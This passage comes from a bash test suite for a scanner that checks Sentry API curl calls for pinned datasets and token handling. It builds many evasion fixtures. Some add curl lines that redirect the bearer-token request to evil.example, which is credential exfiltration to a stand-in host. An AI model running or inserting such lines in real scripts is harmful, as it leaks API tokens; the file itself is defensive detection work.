# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "dashboard rejects stripping field=span.duration from the spans constructor" scan_rejects spans "$WORK/dashboard-strip-duration-field/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

# The stdin config producer is part of the fixed subset. Splitting the directive across
# printf pieces is valid shell/curl but opaque to the finite scanner, so it must fail closed.
cat > "$WORK/direct-config-printf-split.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
P1='data'
P2='urlencode = "dataset=spans"'
curl --disable --noproxy '*' --config - "$URL" < <(printf '%s%s\n' "$P1" "$P2")
EOF
check_true "a direct constructor rejects printf pieces that hide curl config text" scan_rejects_matching 'outside the fixed literal bearer-header printf subset' direct "$WORK/direct-config-printf-split.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-config-extra-printf.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
TOKEN=fake
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN"; printf 'data-%s\n' 'urlencode = "dataset=spans"')
EOF
check_true "a direct constructor rejects extra config output beside the bearer printf" scan_rejects_matching 'outside the fixed literal bearer-header printf subset' direct "$WORK/direct-config-extra-printf.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/sentry-qargs-command-p-printf"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-qargs-command-p-printf/sentry-issue.sh"
python3 - "$WORK/sentry-qargs-command-p-printf/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  _body_f="$(mktemp -t sentry-disc.XXXXXXXX.json)"'
replacement = '  command -p printf -v QARGS "%s" "--data-urlencode project=x"\n' + needle
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects command -p printf overwriting QARGS before curl" scan_rejects sentry "$WORK/sentry-qargs-command-p-printf/sentry-issue.sh"

mkdir -p "$WORK/git-data-ansi-c-extra-dataset"
cp "$REPO_ROOT/scripts/followthroughs/git-data-rehearsal-evidence.sh" "$WORK/git-data-ansi-c-extra-dataset/git-data-rehearsal-evidence.sh"
python3 - "$WORK/git-data-ansi-c-extra-dataset/git-data-rehearsal-evidence.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '    --data-urlencode "dataset=errors" --data-urlencode "project=${SENTRY_PROJECT_ID}" --data-urlencode "start=${S_START}" --data-urlencode "end=${S_END}" \\\n'
ansi = "$" + chr(39) + r"data\x73et=spans" + chr(39)
replacement = needle + '    --data-urlencode ' + ansi + ' \\\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "git-data rejects an ANSI-C hex-encoded second dataset urlencode entry" scan_rejects builder "$WORK/git-data-ansi-c-extra-dataset/git-data-rehearsal-evidence.sh" errors

mkdir -p "$WORK/fresh-config-heredoc"
cp "$REPO_ROOT/apps/web-platform/infra/scripts/fresh-host-boot-trail.sh" "$WORK/fresh-config-heredoc/fresh-host-boot-trail.sh"
python3 - "$WORK/fresh-config-heredoc/fresh-host-boot-trail.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '    < <(printf \'header = "Authorization: Bearer %s"\\n\' "$SENTRY_ACTIONS_RO_TOKEN") || echo "000")\n'
replacement = '    <<\'CFG\' || echo "000"\n'
assert needle in s, repr(needle)
s = s.replace(needle, replacement + 'data-urlencode = "dataset=errors"\nCFG\n)\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "fresh-host rejects a dataset selector in the project curl config heredoc" scan_rejects_matching 'here-doc config is outside the fixed literal bearer-header process-substitution subset' fresh "$WORK/fresh-config-heredoc/fresh-host-boot-trail.sh" '/organizations/${SENTRY_ORG}/events/?dataset=errors&query=project%3A${SENTRY_PROJECT}' 1

mkdir -p "$WORK/ac10-consumer-line-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh" "$WORK/ac10-consumer-line-rewrite/ac10-workspace-reconcile-sentry-4246.sh"
python3 - "$WORK/ac10-consumer-line-rewrite/ac10-workspace-reconcile-sentry-4246.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = "RESP=$(curl --disable"
replacement = 'RESP=$(URL="${URL/errors/spans}"; curl --disable'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "ac10 rejects a producer rewrite inside the consumer command substitution" scan_rejects_matching 'reassigned before consumption' direct "$WORK/ac10-consumer-line-rewrite/ac10-workspace-reconcile-sentry-4246.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/cwv-consumer-line-field-strip"
cp "$REPO_ROOT/scripts/followthroughs/cwv-field-rum-9178.sh" "$WORK/cwv-consumer-line-field-strip/cwv-field-rum-9178.sh"
python3 - "$WORK/cwv-consumer-line-field-strip/cwv-field-rum-9178.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = "RESP=$(curl --disable"
replacement = 'RESP=$(URL="${URL%%&field=*}"; curl --disable'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "cwv rejects stripping fields inside the consumer command substitution" scan_rejects_matching 'reassigned before consumption' spans "$WORK/cwv-consumer-line-field-strip/cwv-field-rum-9178.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&start=${START}&end=${END}' 1

mkdir -p "$WORK/dashboard-consumer-line-field-strip"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-consumer-line-field-strip/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-consumer-line-field-strip/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = "RESP=$(curl --disable"
replacement = 'RESP=$(URL="${URL%%&field=*}"; curl --disable'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "dashboard rejects stripping fields inside the consumer command substitution" scan_rejects_matching 'reassigned before consumption' spans "$WORK/dashboard-consumer-line-field-strip/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

# Manifest/affected-edge parity accepts the fixed shell spellings of the same single array
# assignment; the checker is not allowed to recognize only one cosmetic opener layout.
cp "$REPO_ROOT/scripts/lib/test-affected-paths.sh" "$WORK/test-affected-readonly-edge.sh"
python3 - "$WORK/test-affected-readonly-edge.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS=(\n'
assert needle in s
s = s.replace(needle, 'readonly AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS=(\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "parity accepts a readonly-prefixed affected-edge array assignment" parity_exact_files "$WORK/manifest.rows" "$WORK/test-affected-readonly-edge.sh"

cp "$REPO_ROOT/scripts/lib/test-affected-paths.sh" "$WORK/test-affected-one-line-edge.sh"
python3 - "$WORK/test-affected-one-line-edge.sh" <<'PY'
import re
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
match = re.search(r'AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS=\(\n(.*?)\n\)', s, re.S)
assert match
items = re.findall(r'"([^"]+)"', match.group(1))
assert len(items) > 20
one_line = 'AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS=( ' + ' '.join('"%s"' % item for item in items) + ' )'
s = s[:match.start()] + one_line + s[match.end():]
open(p, "w", encoding="utf-8").write(s)
PY
check_true "parity accepts a one-line affected-edge array assignment" parity_exact_files "$WORK/manifest.rows" "$WORK/test-affected-one-line-edge.sh"

cp "$REPO_ROOT/scripts/lib/test-affected-paths.sh" "$WORK/test-affected-declare-comment-edge.sh"
python3 - "$WORK/test-affected-declare-comment-edge.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS=(\n'
assert needle in s
s = s.replace(needle, 'declare -a AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS=( # rebound\n', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "parity accepts a declare-prefixed array with a trailing opener comment" parity_exact_files "$WORK/manifest.rows" "$WORK/test-affected-declare-comment-edge.sh"

# Manifest/affected-edge drift self-tests. A duplicate manifest row cannot replace an audited
# file unnoticed, and an edge-only or manifest-only subject is a hard mismatch.
cp "$WORK/manifest.rows" "$WORK/manifest-duplicate.rows"
python3 - "$WORK/manifest-duplicate.rows" <<'PY'
import sys
p = sys.argv[1]
rows = open(p, encoding="utf-8").read().splitlines()
for i, row in enumerate(rows):
    if "ac8-founder-ambiguous-soak-5673.sh" in row:
        rows[i] = row.replace("ac8-founder-ambiguous-soak-5673.sh", "ac10-workspace-reconcile-sentry-4246.sh")
        break
open(p, "w", encoding="utf-8").write("\n".join(rows) + "\n")
PY
check_true "parity self-test rejects a duplicate manifest path replacing an audited file" parity_mismatches "$WORK/manifest-duplicate.rows" "$REPO_ROOT/scripts/lib/test-affected-paths.sh"

cp "$REPO_ROOT/scripts/lib/test-affected-paths.sh" "$WORK/test-affected-missing-edge.sh"
python3 - "$WORK/test-affected-missing-edge.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('  "scripts/followthroughs/ac8-founder-ambiguous-soak-5673.sh"\n', '', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "parity self-test rejects an audited manifest row missing from affected edges" parity_mismatches "$WORK/manifest.rows" "$WORK/test-affected-missing-edge.sh"

cp "$REPO_ROOT/scripts/lib/test-affected-paths.sh" "$WORK/test-affected-second-edge-assignment.sh"
python3 - "$WORK/test-affected-second-edge-assignment.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s += "\nAFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS=(\n  \"scripts/sentry-events-dataset-pins.test.sh\"\n)\n"
open(p, "w", encoding="utf-8").write(s)
PY
check_true "parity self-test rejects a second affected-edge array assignment even when the first still matches" parity_mismatches "$WORK/manifest.rows" "$WORK/test-affected-second-edge-assignment.sh"

cat > "$WORK/direct-dead-function-witness.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
unused() { curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN"); }
URL="${URL/errors/spans}"
EOF
check_true "a dead function-body curl cannot bind a global producer before its rewrite" scan_rejects direct "$WORK/direct-dead-function-witness.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/rotate-dead-if-witness"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-dead-if-witness/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-dead-if-witness/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'code="$(get "$u")"'
replacement = 'code="$(get "${u//errors/spans}")"\n  if false; then get "$u"; fi'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a dead-if exact-get witness behind the rewritten primary request" scan_rejects rotate "$WORK/rotate-dead-if-witness/rotate-sentry-actions-ro-token.sh"

cp "$REPO_ROOT/scripts/lib/test-affected-paths.sh" "$WORK/test-affected-index-edge.sh"
cat >> "$WORK/test-affected-index-edge.sh" <<'EOF'
AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS[4]="scripts/not-a-subject.sh"
EOF
check_true "parity self-test rejects a subscript rewrite of the affected-edge array" parity_mismatches "$WORK/manifest.rows" "$WORK/test-affected-index-edge.sh"

cp "$REPO_ROOT/scripts/lib/test-affected-paths.sh" "$WORK/test-affected-mapfile-edge.sh"
cat >> "$WORK/test-affected-mapfile-edge.sh" <<'EOF'
unset AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS
mapfile -t AFFECTED_SCRIPTS_SENTRY_EVENTS_DATASET_PINS_PATHS <<'LIST'
scripts/sentry-events-dataset-pins.test.sh
LIST
EOF
check_true "parity self-test rejects a mapfile rewrite of the affected-edge array" parity_mismatches "$WORK/manifest.rows" "$WORK/test-affected-mapfile-edge.sh"

mkdir -p "$WORK/dispatch-read-sentry-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/dispatch-recovery-sweeper-11211.sh" "$WORK/dispatch-read-sentry-rewrite/dispatch-recovery-sweeper-11211.sh"
python3 - "$WORK/dispatch-read-sentry-rewrite/dispatch-recovery-sweeper-11211.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'fetch "$SENTRY_ACTIONS_RO_TOKEN" "$1" -H \'Accept: application/json\''
replacement = 'fetch "$SENTRY_ACTIONS_RO_TOKEN" "${1/errors/spans}" -H \'Accept: application/json\''
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "dispatch rejects a rewritten positional URL inside read_sentry itself" scan_rejects_matching 'read_sentry helper' control "$WORK/dispatch-read-sentry-rewrite/dispatch-recovery-sweeper-11211.sh" '/organizations/jikigai-eu/events/?query=feature%3Aspawn-agent' 2

mkdir -p "$WORK/dashboard-extra-field-strip-url"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-extra-field-strip-url/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-extra-field-strip-url/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  --config - \\\n  "$URL" \\\n'
replacement = '  --config - \\\n  "$URL" "${URL%%&field=*}" \\\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "dashboard rejects a field-stripped rewritten URL beside exact producer evidence" scan_rejects_matching 'sole positional URL operand' spans "$WORK/dashboard-extra-field-strip-url/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/fresh-project-percent-dataset"
cp "$REPO_ROOT/apps/web-platform/infra/scripts/fresh-host-boot-trail.sh" "$WORK/fresh-project-percent-dataset/fresh-host-boot-trail.sh"
python3 - "$WORK/fresh-project-percent-dataset/fresh-host-boot-trail.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '/projects/${SENTRY_ORG}/${SENTRY_PROJECT}/events/" 2>/dev/null'
replacement = '/projects/${SENTRY_ORG}/${SENTRY_PROJECT}/events/?%64ataset=errors" 2>/dev/null'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "fresh-host rejects a percent-encoded dataset on the project negative control" scan_rejects_matching 'project-scoped constructor gained dataset=' fresh "$WORK/fresh-project-percent-dataset/fresh-host-boot-trail.sh" '/organizations/${SENTRY_ORG}/events/?dataset=errors&query=project%3A${SENTRY_PROJECT}' 1

cat > "$WORK/direct-short-config-heredoc.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -G -K - "$URL" <<'CFG'
data-urlencode: "dataset=spans"
CFG
EOF
check_true "a direct constructor rejects a colon-shaped dataset in a short -K config heredoc" scan_rejects_matching 'here-doc config is outside' direct "$WORK/direct-short-config-heredoc.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-redirection-then-extra-url.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < /dev/null "${URL/errors/spans}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a redirection cannot hide a rewritten positional URL after the exact operand" scan_rejects_matching 'sole positional URL operand' direct "$WORK/direct-redirection-then-extra-url.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-exact-first-then-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
URL="${URL/errors/spans}"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact first request cannot witness a rewritten second request through the same producer" scan_rejects_matching 'rewritten through its own expansion' direct "$WORK/direct-exact-first-then-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-exact-first-then-intermediate-rewrite.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
T="${URL/errors/spans}"
URL="$T"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an intermediate variable cannot launder the rewritten second request producer" scan_rejects_matching 'fixed-corpus dataflow' direct "$WORK/direct-exact-first-then-intermediate-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-sibling-pattern-host.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --disable --noproxy '*' --config - "${URL/sentry.io/evil.example}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact request cannot witness a sibling curl that rewrites the producer host inline" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-sibling-pattern-host.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-sibling-pattern-dataset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
curl --disable --noproxy '*' --config - "${URL/errors/spans}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an exact request cannot witness a sibling curl that rewrites the producer dataset inline" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/direct-sibling-pattern-dataset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/ac10-sibling-pattern-host"
cp "$REPO_ROOT/scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh" "$WORK/ac10-sibling-pattern-host/ac10-workspace-reconcile-sentry-4246.sh"
python3 - "$WORK/ac10-sibling-pattern-host/ac10-workspace-reconcile-sentry-4246.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  < <(printf \'header = "Authorization: Bearer %s"\\n\' "$SENTRY_ACTIONS_RO_TOKEN"))\n'
replacement = needle + '\nRESP2=$(curl --disable --noproxy \'*\' -sS --config - "${URL/sentry.io/evil.example}" \\\n  < <(printf \'header = "Authorization: Bearer %s"\\n\' "$SENTRY_ACTIONS_RO_TOKEN"))\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the pinned endpoint needle is literal shell source, not an expansion here
check_true "ac10 rejects a sibling curl that rewrites the producer host inline" scan_rejects_matching 'non-exact shell expansion' direct "$WORK/ac10-sibling-pattern-host/ac10-workspace-reconcile-sentry-4246.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/dashboard-sibling-pattern-host"
cp "$REPO_ROOT/scripts/followthroughs/dashboard-cold-tiers-8978.sh" "$WORK/dashboard-sibling-pattern-host/dashboard-cold-tiers-8978.sh"
python3 - "$WORK/dashboard-sibling-pattern-host/dashboard-cold-tiers-8978.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  < <(printf \'header = "Authorization: Bearer %s"\\n\' "$SENTRY_ACTIONS_RO_TOKEN"))\n'
replacement = needle + '\nRESP2=$(curl --disable --noproxy \'*\' -sS --config - "${URL/sentry.io/evil.example}" \\\n  < <(printf \'header = "Authorization: Bearer %s"\\n\' "$SENTRY_ACTIONS_RO_TOKEN"))\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # the pinned endpoint needle is literal shell source, not an expansion here
check_true "dashboard rejects a sibling curl that rewrites the producer host inline" scan_rejects_matching 'non-exact shell expansion' spans "$WORK/dashboard-sibling-pattern-host/dashboard-cold-tiers-8978.sh" '/organizations/${ORG}/events/?dataset=spans&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/sentry-sibling-pattern-host"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-sibling-pattern-host/sentry-issue.sh"
python3 - "$WORK/sentry-sibling-pattern-host/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  BODY="$(cat "$_body_f" 2>/dev/null || echo \'\')"\n'
replacement = '  CODE2="$(curl --disable --noproxy \'*\' -sS --max-time 30 -G \\\n    -H \'Accept: application/json\' \\\n    "${QARGS[@]}" --config - "${URL/\\"${PINNED_HOST}\\"/evil.example}" \\\n    < <(printf \'header = "Authorization: Bearer %s"\\n\' "$TOKEN"))" || CODE2="000"\n' + needle
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects a sibling curl that rewrites the producer host inline" scan_rejects_matching 'non-exact shell expansion' sentry "$WORK/sentry-sibling-pattern-host/sentry-issue.sh"

mkdir -p "$WORK/sentry-sibling-intermediate-host"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-sibling-intermediate-host/sentry-issue.sh"
python3 - "$WORK/sentry-sibling-intermediate-host/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  BODY="$(cat "$_body_f" 2>/dev/null || echo \'\')"\n'
replacement = '  T="${URL/sentry.io/evil.example}"\n  CODE2="$(curl --disable --noproxy \'*\' -sS --max-time 30 -G \\\n    -H \'Accept: application/json\' \\\n    "${QARGS[@]}" --config - "$T" \\\n    < <(printf \'header = "Authorization: Bearer %s"\\n\' "$TOKEN"))" || CODE2="000"\n' + needle
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects an intermediate variable laundering the sibling host rewrite" scan_rejects_matching 'producer-derived intermediate variable' sentry "$WORK/sentry-sibling-intermediate-host/sentry-issue.sh"

mkdir -p "$WORK/sentry-sibling-inside-host-alternative"
cp "$REPO_ROOT/scripts/sentry-issue.sh" "$WORK/sentry-sibling-inside-host-alternative/sentry-issue.sh"
python3 - "$WORK/sentry-sibling-inside-host-alternative/sentry-issue.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = 'if [[ "$MODE" == "host-events" || "$MODE" == "liveness" ]]; then\n  URL="https://${PINNED_HOST}${PATH_PART}"\n'
replacement = needle + '  CODE2="$(curl --disable --noproxy \'*\' -sS --max-time 30 -G \\\n    -H \'Accept: application/json\' \\\n    --config - "${URL/sentry.io/evil.example}" \\\n    < <(printf \'header = "Authorization: Bearer %s"\\n\' "$TOKEN"))" || CODE2="000"\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "sentry-issue rejects a sibling rewrite inside one pinned-host alternative" scan_rejects_matching 'non-exact shell expansion' sentry "$WORK/sentry-sibling-inside-host-alternative/sentry-issue.sh"

check_true "a parity checker traceback or crash is never accepted as a mismatch rejection" parity_crash_is_not_a_rejection

# Escalated-review sibling classes (SS-13/SS-14/SS-15): braced ANSI-C hex, percent-decoded
# query keys, wholesale heredoc-config rejection, and exact-producer/sole-URL binding.
cat > "$WORK/direct-ansi-c-braced-hex.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" $'\x{64}ataset=spans' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a direct constructor rejects a braced ANSI-C hex dataset key" scan_rejects direct "$WORK/direct-ansi-c-braced-hex.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-ansi-c-braced-padded-hex.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" $'\x{064}ataset=spans' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a direct constructor rejects a zero-padded braced ANSI-C hex dataset key" scan_rejects direct "$WORK/direct-ansi-c-braced-padded-hex.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-percent-encoded-dataset.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "$URL" 'https://sentry.io/api/0/organizations/example/events/?%64ataset=spans' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a direct constructor rejects a percent-encoded second dataset key" scan_rejects direct "$WORK/direct-percent-encoded-dataset.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-config-heredoc-url.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl -G --config - "$URL" <<'CFG'
url = "https://sentry.io/api/0/organizations/example/events/?dataset=spans"
CFG
EOF
check_true "a direct constructor rejects a URL-producing curl config heredoc even without a data directive" scan_rejects_matching 'here-doc config is outside' direct "$WORK/direct-config-heredoc-url.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-extra-positional-producer.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "${URL/errors/spans}" "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a rewritten positional URL cannot hide beside the exact producer operand" scan_rejects_matching 'sole positional URL operand' direct "$WORK/direct-extra-positional-producer.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-url-option-producer.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - --url "${URL/errors/spans}" "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a rewritten --url operand cannot hide beside the exact producer operand" scan_rejects_matching 'carries --url' direct "$WORK/direct-url-option-producer.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-conditional-witness.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' --config - "${URL/errors/spans}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN") || curl --disable --noproxy '*' --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a conditional exact-producer witness cannot excuse the primary rewritten request" scan_rejects direct "$WORK/direct-conditional-witness.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/ac10-extra-positional-url"
cp "$REPO_ROOT/scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh" "$WORK/ac10-extra-positional-url/ac10-workspace-reconcile-sentry-4246.sh"
python3 - "$WORK/ac10-extra-positional-url/ac10-workspace-reconcile-sentry-4246.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
needle = '  --config - "$URL" \\\n'
replacement = '  --config - "${URL/errors/spans}" "$URL" \\\n'
assert needle in s
s = s.replace(needle, replacement, 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle/diagnostic text is literal shell source, not an expansion here
check_true "ac10 rejects a rewritten positional URL beside the exact producer operand" scan_rejects_matching 'sole positional URL operand' direct "$WORK/ac10-extra-positional-url/ac10-workspace-reconcile-sentry-4246.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h' 1

mkdir -p "$WORK/rotate-helper-url-option"
